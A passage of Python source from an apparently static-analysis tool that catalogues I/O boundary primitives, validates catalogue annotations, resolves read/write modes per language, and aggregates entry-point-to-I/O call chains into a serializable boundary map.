    docstring enumerates from collapsing into one.
    """
    return _mode_discriminated_keys(catalog.primitives)


def target_kind_fallback_boundaries(
    catalog: IoBoundaryCatalog,
) -> dict[tuple[str, str, str], str]:
    """For each target-kind-gated primitive, the boundary an ABSTAINING call gets.

    It is the FIRST of the primitive's rows in ``catalog.primitives``
    (INV-minol) -- which is the ``abstains_to`` row when one is declared, because
    :func:`_apply_abstention_targets` moved it there at load, and the registry
    order otherwise -- i.e. exactly the row ``classify_call`` selects when
    ``_narrow_by_target_kind`` leaves the candidates untouched. Read off the
    same reordered list rather than re-deriving it from ``abstains_to`` so the
    two consumers cannot disagree about what "first" means.

    The taint derivation marks the entry derived from this row
    ``abstention_fallback``, which is what lets an unstamped
    ``bufio.NewScanner`` keep minting (INV-bagok's chosen fallback) and an
    unstamped ``io.WriteString`` keep its ``host_fs`` sink, while a stamp
    that resolves elsewhere still selects one row and one only.
    """
    gated = _target_kind_discriminated_keys(catalog.primitives)
    fallback: dict[tuple[str, str, str], str] = {}
    for p in catalog.primitives:
        key = (p.module, p.name, p.kind)
        if key in gated and key not in fallback:
            fallback[key] = p.boundary
    return fallback


def target_kind_discriminated_primitives(
    catalog: IoBoundaryCatalog,
) -> frozenset[tuple[str, str, str]]:
    """``(module, name, kind)`` triples whose boundary a STREAM ARGUMENT decides.

    The target-kind twin of :func:`mode_discriminated_primitives`, and it exists
    for the same consumer: the taint derivation needs to mark the source it
    derives from the MINTING row as conditional, because the non-minting row
    never becomes a source at all and so cannot compete with it by name.

    Keyed on the primitive rather than the short name for the reason
    :func:`mode_discriminated_primitives` gives (INV-kaduh), which bites
    harder here than it does for modes: ``read`` is c's
    ``unistd.read`` AND a method on half the catalogues, and gating every
    ``read`` on a target kind no analyzer stamps for it would silence them all.
    """
    return _target_kind_discriminated_keys(catalog.primitives)



def suppresses_resource_naming_finding(primitive: "IoPrimitive") -> bool:
    """Whether a finding at this sink may be suppressed as merely resource-naming.

    THREE conditions, and dropping any one of them ships a false-all-clear:

    1. ``resource_naming_args`` is set -- the row was classified at all.
    2. ``resource_is_danger`` is false -- naming the resource is not itself the
       finding (``unlink``/``fopen``/``fclose`` fail here and must never be
       suppressed).
    3. ``content_args`` is EXPLICITLY ``[]`` -- the soundness guard. The sink
       takes no content argument, so there is no other argument the tainted
       value could have reached, and the absence of argument identity in the
       walk cannot mislead us. An ABSENT ``content_args`` is cannot-determine
       and fails this condition.

    A row that declares nothing fails condition 1 and is never suppressed,
    which is what makes the annotation forward-only.
    """
    if not primitive.resource_naming_args:
        return False
    if primitive.resource_is_danger:
        return False
    return primitive.content_args == []


def _validate_returns_handle(
    language: str,
    module_name: str,
    boundary: str,
    row_names: Sequence[str],
    value: object,
) -> bool:
    """Validate a row's ``returns_handle`` marker (WI-patit) and return it.

    Two silent failure modes are refused, as ``boundary_ruling`` and
    ``abstains_to`` refuse theirs: a non-boolean (``returns_handle: "yes"``
    would be truthy and read as a ruling nobody checked), and the marker on a
    row whose boundary is not INBOUND -- it qualifies what a READ hands back, so
    on a write-direction row it would change nothing while reading as a ruling.
    The direction is the registry's (:mod:`io_boundary_types`), not a list here.
    """
    if not isinstance(value, bool):
        raise ValueError(
            f"{language}: {module_name}.{list(row_names)} declares "
            f"returns_handle={value!r}; expected true or false.",
        )
    if not value:
        return False
    if getattr(find_io_boundary(boundary), "direction", None) != DIRECTION_INBOUND:
        raise ValueError(
            f"{language}: {module_name}.{list(row_names)} declares "
            f"returns_handle under {boundary!r}, which is not an inbound "
            f"boundary; the marker qualifies what a READ returns.",
        )
    return True


def _validate_resource_naming(
    language: str,
    module_name: str,
    row_names: Sequence[str],
    spec: object,
) -> dict[str, tuple[Optional[list[int]], Optional[list[int]], bool]]:
    """Validate the ``resource_naming`` map and key it by primitive name.

    KEYED PER FUNCTION, NOT PER ROW, and the reason is structural rather than
    stylistic: a catalogue row is a (module, boundary) group holding a LIST of
    functions, and those functions do not share a class. ``c.yaml``'s stdio row
    holds fourteen names spanning all four -- ``fflush`` takes no content
    argument, ``fclose`` is a path sink where naming IS the danger, ``fprintf``
    mixes a stream with content, ``printf`` has no resource argument at all.
    Rows routinely mix classes like this, so a strictly per-row property could
    not express them.

    Splitting those rows would also work and is deliberately NOT done: row
    ORDER is load-bearing here (an unstamped call abstains to the
    first-declared row, per the WI-lipis stream-reader split), so reshuffling
    four large rows to carry an annotation would move abstention behaviour for
    primitives the annotation does not concern.

    Validated at load for the same reason ``boundary_ruling`` is: every failure
    mode is SILENT, and here a silent one means the suppression gate deciding
    differently from what the catalogue appears to say. A key naming a function
    the row does not declare is the most dangerous of them -- it would annotate
    nothing while reading as an annotation -- so it is an error, not a warning.
    """
    if spec is None:
        return {}
    where = f"{language}: {module_name}"
    if not isinstance(spec, Mapping):
        raise ValueError(
            f"{where} declares resource_naming={spec!r}; expected a mapping of "
            f"primitive name to its annotation."
        )

    def _positions(value: object, key: str, fn: str) -> Optional[list[int]]:
        if value is None:
            return None
        if isinstance(value, (str, bytes)) or not isinstance(value, Sequence):
            raise ValueError(
                f"{where}.{fn} declares {key}={value!r}; expected a list of "
                f"integer argument positions. A scalar would be dropped by the "
                f"row reader and the row would read as annotated."
            )
        out: list[int] = []
        for pos in value:
            if isinstance(pos, bool) or not isinstance(pos, int):
                raise ValueError(
                    f"{where}.{fn} declares {key}={value!r}; every position "
                    f"must be an integer argument index."
                )
            if pos < 0:
                raise ValueError(
                    f"{where}.{fn} declares {key}={value!r}; positions must be "
                    f"non-negative argument indices."
                )
            out.append(pos)
        return out

    resolved: dict[str, tuple[Optional[list[int]], Optional[list[int]], bool]] = {}
    for fn, ann in spec.items():
        if fn not in row_names:
            raise ValueError(
                f"{where} declares resource_naming for {fn!r}, which this row "
                f"does not list. Declared names are {sorted(row_names)}. An "
                f"annotation keyed to a name the row does not carry would "
                f"annotate NOTHING while reading as an annotation."
            )
        if not isinstance(ann, Mapping):
            raise ValueError(
                f"{where}.{fn} declares resource_naming={ann!r}; expected a "
                f"mapping with keys names/content/danger."
            )
        unknown = sorted(set(ann) - {"names", "content", "danger"})
        if unknown:
            raise ValueError(
                f"{where}.{fn} declares unknown resource_naming key(s) "
                f"{unknown}; expected names/content/danger. An unrecognised "
                f"key would be silently ignored."
            )
        naming = _positions(ann.get("names"), "names", fn)
        content = _positions(ann.get("content"), "content", fn)
        danger = bool(ann.get("danger", False))
        if naming is not None and content is not None:
            overlap = sorted(set(naming) & set(content))
            if overlap:
                raise ValueError(
                    f"{where}.{fn} claims position(s) {overlap} as both names "
                    f"and content. One argument cannot both merely name the "
                    f"resource and be the content."
                )
        if danger and naming is None:
            raise ValueError(
                f"{where}.{fn} declares danger without names. The danger bit "
                f"qualifies which positions name the resource; with none it "
                f"qualifies nothing."
            )
        resolved[fn] = (naming, content, danger)
    return resolved


def multi_boundary_reason(
    catalog: IoBoundaryCatalog,
    qualified_name: str,
) -> Optional[str]:
    """WHY is this primitive catalogued under several boundaries? (INV-vaduk)

    The one predicate every consumer should ask. Returns ``None`` for a
    single-boundary primitive and for one the catalogue does not carry;
    otherwise exactly one of:

    * :data:`MULTI_BOUNDARY_REASON_MODE` — an argument settles it per call
      (``builtins.open``'s mode string). Checked FIRST, because a
      mode-discriminated primitive is fully resolved at match time and the
      other reasons would be answering a question that no longer exists.
    * :data:`MULTI_BOUNDARY_REASON_SIMULTANEOUS` — every boundary is true at
      once (``scala.sys.process.Process.apply`` launches AND writes).
    * :data:`BOUNDARY_RULING_UNDECIDABLE` — exactly one is true; the call
      site cannot know which.
    * :data:`BOUNDARY_RULING_UNRULED` — an open question.

    This is the one place the four are told apart. Mode and simultaneous are
    each recoverable from their own source, but the other two differ only by
    the ``boundary_ruling`` declaration, so a consumer that needs to know
    whether a boundary set is trustworthy asks here.

    Raises:
        ValueError: if the primitive's rows disagree about
            ``boundary_ruling``. The ruling is a property of the PRIMITIVE
            while its rows live in different YAML sections by construction —
            one per boundary — so a half-declared pair would be live or inert
            depending on which section a later editor happened to update.
            That is the row-order dependence this whole mechanism removes,
            wearing a new hat, so it fails loudly exactly as
            ``simultaneous_boundaries_for`` does.
    """
    rows = [p for p in catalog.primitives if p.qualified_name == qualified_name]
    if len(rows) < 2:
        return None
    if len({p.boundary for p in rows}) < 2:
        return None

    short = qualified_name.rsplit(".", 1)[-1]
    discriminated = mode_discriminated_names(catalog)
    if qualified_name in discriminated or short in discriminated:
        return MULTI_BOUNDARY_REASON_MODE

    if catalog.simultaneous_boundaries_for(qualified_name):
        return MULTI_BOUNDARY_REASON_SIMULTANEOUS

    rulings = {p.boundary_ruling for p in rows}
    if len(rulings) > 1:
        declared = sorted(
            f"{p.boundary}={p.boundary_ruling!r}" for p in rows
        )
        raise ValueError(
            f"{qualified_name}: rows disagree about `boundary_ruling` "
            f"({declared}). It is a property of the primitive, so every row "
            f"for it must agree — a half-declared pair silently reintroduces "
            f"the row-order dependence it exists to "
            f"remove."
        )
    return rulings.pop()


def unruled_multi_boundary_primitives(
    catalogs: "Mapping[str, IoBoundaryCatalog]",
) -> list[str]:
    """``lang:qualified_name`` for every primitive with an unruled boundary set.

    Visible debt, reported rather than hidden — the
    ``write_discipline: unaudited`` pattern. A gate pins this list exactly, so
    a new open question cannot be added quietly and a resolved one must be
    struck from the pin.
    """
    out: list[str] = []
    for lang, catalog in catalogs.items():
        names = {p.qualified_name for p in catalog.primitives}
        for qualified_name in sorted(names):
            if (
                multi_boundary_reason(catalog, qualified_name)
                == BOUNDARY_RULING_UNRULED
            ):
                out.append(f"{lang}:{qualified_name}")
    return sorted(out)


def mode_discriminated_names(catalog: IoBoundaryCatalog) -> frozenset[str]:
    """Short names of ``catalog``'s mode-discriminated primitives.

    The EMITTER's view of :func:`mode_discriminated_primitives`: an analyzer
    knows it is looking at ``open(...)`` before it knows the receiver resolves
    to ``builtins``, so it can only ask by short name. Derived from the triple
    form rather than recomputed, so the two views cannot answer differently.
    """
    return frozenset(name for _module, name, _kind in
                     mode_discriminated_primitives(catalog))


@dataclass(frozen=True)
class ModeArgument:
    """Where a mode-discriminated primitive's mode literal sits at a call site.

    Attributes:
        position: Zero-based index among positional arguments.
        keyword: Keyword name, for languages that have them. ``None`` where the
            language does not (C), which is a real distinction and not a
            placeholder — a keyword lookup in C would silently never match.
    """

    position: int
    keyword: Optional[str] = None  # axis: free-text — the target language's own keyword spelling for this argument, compared for equality against a call site's keyword; not enumerable across languages.
    #: For a language whose mode is a bitwise OR of named FLAGS rather than a
    #: string (Go's ``os.O_WRONLY|os.O_CREATE``): each flag name and the mode
    #: it implies. The producer reads the names off the argument when it is
    #: not a string literal; any write flag makes the call ``"w"`` (WI-ninuz).
    flag_modes: Optional[Mapping[str, str]] = None


# Where each language puts the mode argument of each mode-discriminated
# primitive. DATA, in core, next to the catalogue that decides which primitives
# need it — deliberately NOT a private table inside one analyzer: per-analyzer
# tables let py.py know ``open``'s mode is positional argument 1 while c.py
# knows nothing, and no test can see the gap because neither file mentions
# the other (INV-kaduh).
#
# ``test_io_mode_discrimination.py`` asserts this covers every primitive the
# LIVE catalogues declare mode-discriminated, so the next language to declare
# one fails there rather than classifying its every write as a read.
#
# Languages inheriting a catalogue inherit this table through
# :func:`mode_argument_for`, exactly as they inherit the rows — a copied ``cpp``
# entry would be a second home for one fact and would drift on the first edit.
#: POSIX ``<fcntl.h>`` access and creation flags and the mode each implies.
_POSIX_OPEN_FLAG_MODES: Mapping[str, str] = {
    "O_RDONLY": "r", "O_WRONLY": "w", "O_RDWR": "w",
    "O_APPEND": "w", "O_CREAT": "w", "O_TRUNC": "w",
}

_MODE_ARGUMENT_POSITIONS: dict[str, dict[str, ModeArgument]] = {
    "python": {
        "open": ModeArgument(position=1, keyword="mode"),
        # The archive/descriptor constructors are
        # dual-classified like open and put mode in the same seat —
        # GzipFile(filename, mode), TarFile(name, mode), ZipFile(file, mode),
        # FileIO(file, mode). gzip.open / tarfile.open share the "open" entry
        # above.
        "GzipFile": ModeArgument(position=1, keyword="mode"),
        "TarFile": ModeArgument(position=1, keyword="mode"),
        "ZipFile": ModeArgument(position=1, keyword="mode"),
        "FileIO": ModeArgument(position=1, keyword="mode"),
        # TarFile's classmethod constructors (TarFile.open shares "open"):
        # taropen(name, mode), gzopen/bz2open/xzopen(name, mode, ...).
        "taropen": ModeArgument(position=1, keyword="mode"),
        "gzopen": ModeArgument(position=1, keyword="mode"),
        "bz2open": ModeArgument(position=1, keyword="mode"),
        "xzopen": ModeArgument(position=1, keyword="mode"),
        # argparse.FileType(mode='r', ...): the opener it returns reads or
        # writes by the mode fixed here.
        "FileType": ModeArgument(position=0, keyword="mode"),
    },
    # POSIX ``open(path, flags)`` / ``openat(dirfd, path, flags)`` take Go's
    # shape -- the mode is the NAMES of OR-ed flag macros (WI-bulub).
    "c": {
        "fopen": ModeArgument(position=1),
        "open": ModeArgument(position=1, flag_modes=_POSIX_OPEN_FLAG_MODES),
        "openat": ModeArgument(position=2, flag_modes=_POSIX_OPEN_FLAG_MODES),
    },
    # Node's ``fs.open(path, flags[, mode], cb)`` /
    # ``fs.openSync(path, flags)`` / ``fs.promises.open(path, flags)`` put the
    # catalogue's "mode" -- the FLAGS string, 'r' / 'w' / 'a+' / 'wx' -- at
    # positional 1, with no keyword form. ``fs.promises.open`` shares the
    # ``open`` entry, the way gzip.open shares python's. typescript reaches
    # this table as javascript's ALIAS (``_CATALOG_ALIASES``), resolved in
    # :func:`mode_argument_for` beside the parent hop (WI-nolut).
    "javascript": {
        "open": ModeArgument(position=1),
        "openSync": ModeArgument(position=1),
    },
    # ``os.OpenFile(name, flag, perm)``. The flag is package constants OR-ed
    # together, so the mode is read from their NAMES (WI-ninuz).
    "go": {
        "OpenFile": ModeArgument(position=1, flag_modes={
            "O_RDONLY": "r", "O_WRONLY": "w", "O_RDWR": "w",
            "O_APPEND": "w", "O_CREATE": "w", "O_TRUNC": "w",
        }),
    },
}


def mode_argument_for(language: str, short_name: str) -> Optional[ModeArgument]:
    """Where ``language`` puts ``short_name``'s mode argument, if it knows.

    ``None`` means no analyzer can supply a mode for this primitive, which is
    the condition the parity test refuses when the catalogue also declares the
    primitive mode-discriminated.
    """
    language = _CATALOG_ALIASES.get(language, language)
    table = _MODE_ARGUMENT_POSITIONS.get(language)
    if table is None:
        parent = _CATALOG_PARENTS.get(language)
        if parent is None:
            return None
        table = _MODE_ARGUMENT_POSITIONS.get(parent)
        if table is None:
            return None
    return table.get(short_name)


def select_by_mode(
    candidates: Sequence[IoPrimitive],
    io_modes: Optional[Sequence[Optional[str]]],
) -> Optional[IoPrimitive]:
    """Pick the row matching ``io_mode`` from a dual-classified candidate set.

    The single predicate both the boundary tagger and the taint sink matcher
    consume. A single candidate is returned unchanged — the overwhelming
    majority of primitives are not dual-classified and must not pay for this.
    """
    if not candidates:
        return None
    if len(candidates) == 1:
        return candidates[0]
    # A DECLARED abstention target outranks the mode default, and only the
    # mode default -- positive mode evidence still decides below (INV-fatok).
    #
    # WITHOUT THIS THE DECLARATION IS INERT, and reordering the candidate list
    # cannot save it. ``resolve_mode_boundary_across_sites`` answers ``fs_read``
    # for an ABSENT mode (deliberately: guessing ``fs_write`` from ignorance
    # would re-create the false positives the mode gate removes), so the loop
    # below selects whatever ``fs_read`` row is present no matter where it sits
    # in the list. That is right for ``builtins.open``, whose mode really is
    # the discriminator and whose absence really does mean a read. It is a
    # category error for a primitive with no mode argument at all:
    # ``bufio.NewScanner`` is discriminated by its STREAM ARGUMENT, and
    # without this the mode seam would answer a question it was never asked.
    # Reordering the rows does not help: with ``ipc_recv`` first, an
    # unstamped call would still select ``fs_read``, because the list order
    # never reaches the decision.
    if not io_modes:
        declared = {c.abstains_to for c in candidates if c.abstains_to}
        if len(declared) == 1:
            target = declared.pop()
            for cand in candidates:
                if cand.boundary == target:
                    return cand
    wanted = resolve_mode_boundary_across_sites(io_modes)
    for cand in candidates:
        if cand.boundary == wanted:
            return cand
    return candidates[0]


def match_edge_to_primitive(
    catalog: IoBoundaryCatalog,
    callee_name: str,
) -> Optional[IoPrimitive]:
    """Match a call-edge target name against the I/O primitive catalog.

    Tries qualified name first, then short (unqualified) name. Returns
    the first match or None.
    """
    return catalog.lookup(callee_name)


# ---------------------------------------------------------------------------
# Boundary map computation (ADR-0016 Phase 1c)
# ---------------------------------------------------------------------------


#: The two ADR-0041 §3 ecosystem values :func:`module_ecosystem` returns, and
#: the bucket :func:`untraced_modules` files a ``None`` under.
ECOSYSTEM_STDLIB = "stdlib"
ECOSYSTEM_THIRD_PARTY = "third_party"
ECOSYSTEM_UNKNOWN = "unknown"
#: The ``untraced_modules`` group of the repository's own modules (WI-tobit):
#: not an ecosystem, so not an ``ecosystem`` stamp value, only a group key.
UNTRACED_FIRST_PARTY = "first_party"


def module_ecosystem(catalog: IoBoundaryCatalog, module: str) -> Optional[str]:
    """``"stdlib"`` / ``"third_party"`` for ``module`` under ``catalog``, or None.

    THE ONE HOME of the ADR-0041 §3 ecosystem predicate. Both the
    boundary-node stamp (``commands.supply_chain_summary._make_ecosystem_classifier``) and
    ``verify_claims``'s raw-edge walk ask it (WI-pogar); a second copy of "is
    this a dependency" is how the stamp and the verdict would come to disagree
    about one module.

    NONE WHEN THE LANGUAGE ENUMERATES NO STANDARD LIBRARY -- every catalogue
    but Python's today -- because "not in the set" is then indistinguishable
    from "set unknown", and calling a runtime module a dependency would send a
    reader to ``--trace-deps`` for code that ships with the interpreter.

    RECOGNITION, NOT EXAMINATION (:meth:`IoBoundaryCatalog.is_stdlib_module`):
    this labels a call, it never decides whether one was examined.
    """
    if not (catalog.stdlib_modules or catalog.stdlib_prefixes):
        return None
    if catalog.is_stdlib_module(module):
        return ECOSYSTEM_STDLIB
    return ECOSYSTEM_THIRD_PARTY


def untraced_modules(chains: Iterable["IoChain"]) -> dict[str, list[str]]:
    """The modules behind the ``external_potential`` chains, by ecosystem.

    A call into source this analysis did not read, that no row classifies,
    has UNKNOWN I/O (WI-pogar, ADR-0016 §7). ``external_potential`` is exactly
    that population (its dst is a synthetic ``external_boundary`` stub), so
    this reads it rather than defining a second one. A chain under any OTHER
    boundary is a detection -- a row classified the call -- and is not
    I/O-unknown, even when the row is a community one into a dependency.

    The module is the one the call edge stated (``IoChain.io_module``: its
    ``dst_ref``, else the dst id's path slot, :func:`ir.symbol_path_slot`), the
    module ``verify_claims``' uncatalogued-module gate names, so the two
    commands list one call under one spelling. A slot naming several modules
    (a C / C++ ``#include`` set) is listed one module per disjunct the
    catalogue has not enumerated (``IoChain.untraced_as``,
    :func:`unenumerated_disjuncts`), as verify-claims lists it. A C / C++ call's headers are on
    its edge, not in its external node's id (INV-mujov, ruling C4). Grouped under
    ``third_party`` (an untraced dependency), ``stdlib`` (a runtime module the
    catalogue has not enumerated) and ``unknown`` (no stdlib enumeration for
    the language: either one), and ``first_party``: a module
    :func:`is_first_party_module` calls the repository's own, by the predicate
    verify-claims suppresses such a call by (``IoChain.first_party``), so a
    call the analysis did not resolve into the repository's own package is not
    listed as a dependency (WI-tobit). Every key is present, lists sorted.
    """
    groups: dict[str, set[str]] = {
        ECOSYSTEM_THIRD_PARTY: set(), ECOSYSTEM_STDLIB: set(), ECOSYSTEM_UNKNOWN: set(),
        UNTRACED_FIRST_PARTY: set(),
    }
    for chain in chains:
        if chain.boundary != "external_potential":
            continue
        modules = chain.untraced_as or (
            chain.io_module or symbol_path_slot(chain.io_edge_dst),
        )
        key = (
            UNTRACED_FIRST_PARTY if chain.first_party
            else chain.dst_ecosystem if chain.dst_ecosystem in (
                ECOSYSTEM_THIRD_PARTY, ECOSYSTEM_STDLIB)
            else ECOSYSTEM_UNKNOWN
        )
        groups[key].update(modules)
    return {key: sorted(mods) for key, mods in groups.items()}


@dataclass
class IoChain:
    """A call chain from an entry point to an I/O boundary call.

    Attributes:
        boundary: The I/O boundary type (e.g., "fs_read").
        primitive: The matched I/O primitive qualified name.
        io_edge_src: The symbol ID of the caller of the I/O primitive.
        io_edge_dst: The symbol ID of the I/O primitive itself.
        entry_points: Set of entry-point symbol IDs that can reach this I/O call.
        dst_tier: ``supply_chain.tier`` of the io_edge_dst symbol when known.
            None when the caller did not pass a ``nodes_by_id`` lookup or the
            dst is not present in the lookup (older JSON files may lack
            external boundary nodes).
        dst_tier_name: Human-readable tier name (``"first_party"`` /
            ``"internal_dep"`` / ``"external_dep"`` / ``"derived"``).
        dst_external_boundary: True when the dst is a synthetic
            ``meta.external_boundary`` node (i.e., the call reaches into
            code that hypergumbo did not analyze).
        dst_classification_unreliable: Set on
            ``boundary="external_potential"`` chains whose source
            language has ``status: in_progress``. The chain is emitted
            because the dst is an external boundary node, but absence
            from the (incomplete) catalog does not authoritatively mean
            the dst is third-party — the language's stdlib enumeration
            isn't yet provenance-validated.
        dst_ecosystem: The dst node's ADR-0041 §3 ``meta.ecosystem`` stamp --
            ``"stdlib"`` (the language runtime), ``"third_party"`` (a
            dependency) or ``None`` (not an external dst, or a language whose
            standard library is not enumerated, so the two cannot be told
            apart). Copied, never re-derived: ``create_boundary_nodes``
            stamped it through :func:`module_ecosystem`. On an
            ``external_potential`` chain ``"third_party"`` is what makes the
            call an UNTRACED DEPENDENCY -- its source was not analysed, so its
            I/O is unknown rather than absent (WI-pogar, ADR-0016 §7).
        io_module: The module the call EDGE stated for its target
            (``dst_ref.module_path``, else the dst id's path slot) on an
            ``external_potential`` chain; ``""`` on the others. Not serialized:
            ``primitive`` already spells it. Kept because the dst id no longer
            does for a C / C++ call, whose external node is keyed by (language,
            name) while its headers stay on the edge (INV-mujov, ruling C4).
        unvouched: ``True`` when the row that classified the call is a
            COMMUNITY row hypergumbo does not vouch for (the edge's
            ``io_unvouched`` stamp, ADR-0047). The chain is still a detection;
            verify-claims counts the same call as unexamined, and this is what
            tells the two answers apart (WI-tobit). Serialized; ``False`` on
            ``external_potential`` chains, which no row classified.
        first_party: ``True`` on an ``external_potential`` chain whose module
            :func:`is_first_party_module` calls the repository's own (the
            predicate verify-claims suppresses by). Not serialized: it decides
            the :func:`untraced_modules` group the module is listed in.
        untraced_as: The module(s) :func:`untraced_modules` lists for an
            ``external_potential`` chain: the unenumerated disjuncts of a
            multi-module slot, each under the catalogue's key
            (:func:`unenumerated_disjuncts`), else the slot itself. Empty on
            every other chain, where ``io_module`` (or the dst id) stands.
    """

    boundary: str  # axis: io-boundary
    primitive: str  # axis: free-text — the matched primitive's qualified name, carried for display and for the deduplicated ``primitives_used`` list; no consumer branches on it.
    io_edge_src: NodeId  # axis: identity
    io_edge_dst: str  # axis: identity
    entry_points: list[str] = field(default_factory=list)
    dst_tier: Optional[int] = None
    dst_tier_name: Optional[str] = None  # axis: bounded-enum
    dst_external_boundary: bool = False
    dst_classification_unreliable: bool = False
    dst_ecosystem: Optional[str] = None  # axis: bounded-enum — "stdlib" / "third_party" / None, the ADR-0041 §3 ecosystem vocabulary (see docstring)
    io_module: str = ""  # axis: module-key
    untraced_as: tuple[str, ...] = ()
    unvouched: bool = False
    first_party: bool = False

    def to_dict(self) -> dict[str, Any]:
        """Serialize to JSON-friendly dict including high-risk flag."""
        return {
            "boundary": self.boundary,
            "primitive": self.primitive,
            "io_edge_src": self.io_edge_src,
            "io_edge_dst": self.io_edge_dst,
            "entry_points": self.entry_points,
            "high_risk": is_high_risk(self.primitive),
            "dst_tier": self.dst_tier,
            "dst_tier_name": self.dst_tier_name,
            "dst_external_boundary": self.dst_external_boundary,
            "dst_classification_unreliable": (
                self.dst_classification_unreliable
            ),
            "dst_ecosystem": self.dst_ecosystem,
            "unvouched": self.unvouched,
        }


@dataclass
class BoundaryMapEntry:
    """Aggregated boundary map for one boundary type.

    Attributes:
        boundary: The I/O boundary type.
        chains: Individual I/O chains reaching this boundary.
        entry_points: Deduplicated entry-point symbol IDs across all chains.
        primitives_used: Deduplicated I/O primitive names across all chains.
    """

    boundary: str  # axis: io-boundary
    chains: list[IoChain] = field(default_factory=list)
    entry_points: list[str] = field(default_factory=list)
    primitives_used: list[str] = field(default_factory=list)
    leaf_callers: list[str] = field(default_factory=list)
    entry_points_per_leaf: dict[str, list[str]] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        """Serialize to JSON-friendly dict.

        Includes per-primitive counts, per-chain detail, and a
        high-risk flag indicating whether any chain uses a high-risk
        primitive (a display-only marker scoped to subprocess launches;
        see ``HIGH_RISK_PRIMITIVES``).

        Also emits the leaf-caller roll-ups (leaf_callers +
        entry_points_per_leaf; WI-darad) so taint-style reasoning can keep the
        EP→concrete-caller→sink association even when many concrete
        callers share a helper (the 'slack.Notify / discord.Notify /
        pushover.Notify → request → http.NewRequest' case).
        """
        prim_counts: dict[str, int] = {}
        for chain in self.chains:
            prim_counts[chain.primitive] = prim_counts.get(chain.primitive, 0) + 1
        return {
            "boundary": self.boundary,
            "chain_count": len(self.chains),
            "entry_points": self.entry_points,
            "primitives_used": self.primitives_used,
            "primitive_counts": prim_counts,
            "chains": [c.to_dict() for c in self.chains],
            "has_high_risk": any(
                is_high_risk(c.primitive) for c in self.chains
            ),
            "leaf_callers": self.leaf_callers,
            "entry_points_per_leaf": self.entry_points_per_leaf,
        }


@dataclass
class BoundaryMap:
    """Complete I/O boundary map for a repository.

    Attributes:
        entries: Mapping from boundary type to aggregated entry.
        total_io_edges: The REAL/verified I/O surface — chain count across
            confirmed boundary categories, EXCLUDING the disclosed-only
            buckets (``external_potential``, ``command_launch``,
            ``net_listen``, ``db_compose``, ``ipc_listen``). INV-pubom
            canonical definition (WI-huhit/WI-foduh): ``sum(len(e.chains) for
            k, e in entries.items() if k not in _DISCLOSED_ONLY_BOUNDARIES)``.
            Counting ``external_potential`` — potential, unverified I/O —
            would let a consumer reading the headline as "I/O surface"
            over-count; it is disclosed separately in
            ``external_potential_edges``. The unfiltered serializer
            (``BoundaryMap.to_dict``), the filtered ``cmd_io_boundaries`` JSON
            path, AND the text headline all agree on this real-categories count.
        external_potential_edges: Chain count of the ``external_potential``
            bucket (unclassified calls into named external modules — potential,
            unverified I/O),
            disclosed separately so it does not inflate ``total_io_edges``.
        command_launch_edges: Chain count of the ``command_launch`` bucket
            (WI-javoh) — command-mediated external-program launches (a shell
            ``curl``/``git``/``rm`` etc.). Every launch IS a subprocess crossing
            (ADR-0016 §1 "all launches risky"), but the population is
            high-volume-and-low-per-command-signal on devops repos, so — by the
            same count-vs-disclose doctrine that excludes ``external_potential``
            — it is DISCLOSED here and EXCLUDED from ``total_io_edges`` rather
            than inflating the curated stdlib subprocess headline. Unlike
            ``external_potential`` these are NOT speculative: a lexed ``curl`` is
            a definite launch, just deliberately not counted in the verified
            catalog surface.
    """

    entries: dict[str, BoundaryMapEntry] = field(default_factory=dict)
    total_io_edges: int = 0
    external_potential_edges: int = 0
    command_launch_edges: int = 0
    #: Chain count of the ``net_listen`` bucket (ADR-0049). Disclosed in its own
    #: field for the same reason as its two neighbours: a deferred crossing is a
    #: REAL crossing the analysis cannot attribute to this call, so hiding it
    #: would understate the surface while folding it into ``total_io_edges``
    #: would claim it as verified I/O. Neither is true; it gets its own number.
    net_listen_edges: int = 0
    #: Chain count of the ``db_compose`` bucket (WI-fasap) -- the database twin
    #: of ``net_listen``, disclosed for the same reason.
    db_compose_edges: int = 0
    #: Chain count of the ``ipc_listen`` bucket (WI-gaziv) -- the local-IPC
    #: twin of ``net_listen``, disclosed for the same reason.
    ipc_listen_edges: int = 0
    #: The modules behind the ``external_potential`` chains, grouped by
    #: ``dst_ecosystem`` (:func:`untraced_modules`; WI-pogar). Each is a module
    #: this analysis called into without reading its source and without a row
    #: to classify the call, so its I/O is UNKNOWN -- the ``third_party`` group
    #: is untraced dependency source (ADR-0016 §7). Every key is always
    #: present so a consumer never reads a missing one as "nothing untraced".
    untraced_modules: dict[str, list[str]] = field(
        default_factory=lambda: untraced_modules(()),
    )

    def to_dict(self) -> dict[str, Any]:
        """Serialize to JSON-friendly dict.

        Top-level keys form the io-boundaries wire contract pinned by
        :data:`IO_BOUNDARIES_SCHEMA_VERSION`. Anyone adding/removing
        keys here must bump that constant; the property tests in
        ``test_io_boundary.py::TestIoBoundariesEnvelopeSchema`` will
        fire if the contract drifts silently.
        """
        return {
            "schema_version": IO_BOUNDARIES_SCHEMA_VERSION,
            "total_io_edges": self.total_io_edges,
            "external_potential_edges": self.external_potential_edges,
            "command_launch_edges": self.command_launch_edges,
            "net_listen_edges": self.net_listen_edges,
            "db_compose_edges": self.db_compose_edges,
            "ipc_listen_edges": self.ipc_listen_edges,
            "untraced_modules": self.untraced_modules,
            "boundaries": {
                k: v.to_dict() for k, v in sorted(self.entries.items())
            },
        }


# This set holds relationship-axis values (``calls``, ``instantiates``,
# ``references``, ``module_attr_ref``, ``dispatches_to``; ADR-0023 §6,
# WI-sahab-fatoz). ``calls`` is a member, so bridges folded into
# ``calls`` + ``meta["bridge_kind"]`` (the endpoint_shape fold) still
# match. The folded gRPC RPC-implementation edge (``implements`` +
# ``meta['protocol']='grpc'``, audit-findings 0016) is matched by the
# is_grpc_rpc_implementation predicate (``_is_traceable_edge``), not by
# membership.
_TRACEABLE_EDGE_TYPES = frozenset({
    "calls", "instantiates", "dispatches_to", "references",
    # Attribute reads of imported modules (e.g. os.environ, sys.argv) — lets
    # IO-primitive ``attributes:`` YAML entries become reachable from the
    # taint-style backward BFS that computes entry-point chains (WI-guhok).
    "module_attr_ref",
    # ipc_event / message_send / websocket_message / message_queue all fold to
    # event_publishes; the canonical name keeps the reverse-graph traversal
    # crossing async-channel boundaries (audit-findings 0002, WI-hahap-farid).
    "event_publishes",
    # Protocol-call family (WI-vumum-juvil) folds to 'calls' +
    # meta['protocol'], so HTTP/gRPC/GraphQL call traversals transfer via
    # the canonical 'calls' member. A gRPC RPC implementation is
